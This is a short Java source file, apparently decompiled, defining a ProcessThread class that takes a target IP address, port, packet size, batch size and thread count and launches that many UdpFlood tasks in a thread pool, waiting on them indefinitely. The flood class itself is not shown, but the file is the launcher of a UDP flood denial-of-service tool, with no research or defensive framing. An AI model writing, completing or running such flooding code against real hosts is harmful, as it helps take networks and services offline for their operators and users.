import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;

class ProcessThread implements Runnable {
   private String ip;
   private int port;
   private String choice;
   private int batchSize;
   private int packetSize;
   private int threads;

   public ProcessThread(String var1, int var2, String var3, int var4, int var5, int var6) {
      this.ip = var1;
      this.port = var2;
      this.choice = var3;
      this.batchSize = var4;
      this.packetSize = var5;
      this.threads = var6;
   }

   public void run() {
      ExecutorService var1 = Executors.newFixedThreadPool(this.threads);

      for(int var2 = 0; var2 < this.threads; ++var2) {
         var1.submit(new UdpFlood(this.ip, this.port, this.packetSize, this.batchSize));
      }

      var1.shutdown();

      try {
         var1.awaitTermination(Long.MAX_VALUE, TimeUnit.NANOSECONDS);
      } catch (InterruptedException var3) {
         Thread.currentThread().interrupt();
      }

   }
}
